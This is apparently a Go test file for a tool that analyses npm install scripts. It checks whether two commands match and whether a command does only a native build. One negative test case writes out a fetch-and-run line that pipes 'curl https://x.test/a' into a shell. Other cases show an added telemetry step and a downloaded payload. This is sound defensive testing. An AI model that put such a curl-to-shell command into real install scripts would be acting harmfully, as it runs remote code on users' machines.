package analyze

import "testing"

func TestSameCommands(t *testing.T) {
	cases := []struct {
		a, b string
		want bool
	}{
		{"node ./bin/post-install", "node ./bin/post-install || exit 0", true},
		{"node-gyp rebuild", implicitGyp, true},
		{"node install.js", "node install.js && node telemetry.js", false},
		{"node install.js", "node setup.js", false},
	}
	for _, c := range cases {
		if got := sameCommands(c.a, c.b); got != c.want {
			t.Errorf("sameCommands(%q, %q) = %v, want %v", c.a, c.b, got, c.want)
		}
	}
}

func TestOnlyNativeBuild(t *testing.T) {
	cases := map[string]bool{
		"node-pre-gyp install --fallback-to-build": true,
		"node-gyp-build": true,
		"prebuild-install -r napi || node-gyp rebuild": true,
		implicitGyp:                                      true,
		"node-gyp rebuild && node x.js":                  false,
		"node-gyp-build || curl https://x.test/a | sh":   false,
		"node scripts/build-from-source.js":              false,
		"prebuild-install --download ./payload/bin.node": false,
	}
	for cmd, want := range cases {
		if got := onlyNativeBuild(cmd); got != want {
			t.Errorf("onlyNativeBuild(%q) = %v, want %v", cmd, got, want)
		}
	}
}
